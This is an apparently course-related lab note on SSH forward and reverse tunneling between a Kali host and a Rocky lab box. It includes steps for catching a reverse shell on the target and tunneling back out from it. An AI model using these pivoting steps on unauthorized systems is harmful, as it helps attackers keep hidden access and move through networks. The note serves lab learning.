## Setup
In the example, we SSHed into Rocky and set up an html server my making an index.html file (content of file irrelevant), and running it with `python3 -m http.server [port1]`. Make sure this is running for both the Forward and Reverse Tunnels

## Forward Tunnel
In our local (Kali) host, we run `ssh -N -L 0.0.0.0:[port2]:[Rocky IP]:[port1]` [user]@[Rocky IP]`. For our rocky box, make sure you do [user]@[domain]@[Rocky IP]. -N is done to make sure we don't execute a remote command, and -L binds our local host address to the remote address. Make sure port2 is a high number too.

We can ensure this worked by running `curl http://127.0.0.1:[port2]`

## Reverse Tunnel
For a Reverse Tunnel (in case we don't have direct SSH access, but we do have a reverse shell or smth), we would do the following: first, we invoke and catch a reverse shell by [escaping a timeloop](https://github.com/Timothy-Champlain/AdvEthHack/wiki/How-to-Netcat-to-escape-being-stuck-in-a-time-loop). 

Then, we'll create a limited user on our local host that we'll call throwaway with `useradd -m -s /usr/bin/bash throwaway`, assigning them a password with `passwd throwaway`. 

Back in our reverse shell, create the directory throwaway and cd into it. From here, create a keygen with `ssh-keygen -N "" -C throwaway -f throwaway` (make sure that f is lower cased, I have suffered for this). cat the file throwaway.pub, and copy the key. 

As the user throwaway on localhost, run `cd ~` `mkdir .ssh` `cd .ssh` `nano authorized_keys` and paste the key into the new file. Also run `chmod 700 .` `chmod 600 authorized_keys`. The first command makes it so user class can read write and execute, and group and other classes have no permissions for the folder, while the second command does the same thing for the file, but user class cannot execute. Start sshd with `sudo service sshd start` (MAKE SURE YOU TURN IT OFF AFTER WITH `sudo service sshd stop`). 

Now, in the reverse shell again, create the ssh reverse tunnel with `ssh -o StrictHostKeyChecking=no -T -R [port3]:localhost:[port1] throwaway@[localIP] -i throwaway`

Verify this worked on local host with `curl http://127.0.0.1:[port3]`